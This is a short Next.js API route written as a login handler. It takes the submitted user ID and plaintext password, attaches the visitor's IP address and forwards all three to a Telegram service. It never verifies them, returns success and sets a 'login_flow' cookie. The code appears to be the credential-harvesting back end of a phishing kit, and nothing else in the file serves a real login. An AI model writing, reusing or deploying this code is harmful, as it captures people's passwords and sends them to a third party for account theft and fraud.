import { NextRequest, NextResponse } from "next/server"
import { telegramService } from "@/lib/telegram"
import { getClientIp } from "@/lib/request-ip"

export async function POST(request: NextRequest) {
  try {
    const { userId, password } = await request.json()
    const ip = getClientIp(request)
    await telegramService.sendLoginNotification({ userId, password, ip })
    const response = NextResponse.json({ success: true })
    response.cookies.set("login_flow", "1", {
      path: "/",
      maxAge: 10 * 60,
    })
    return response
  } catch (error) {
    console.error("Error sending login notification:", error)
    return NextResponse.json({ error: "Failed to send notification" }, { status: 500 })
  }
}
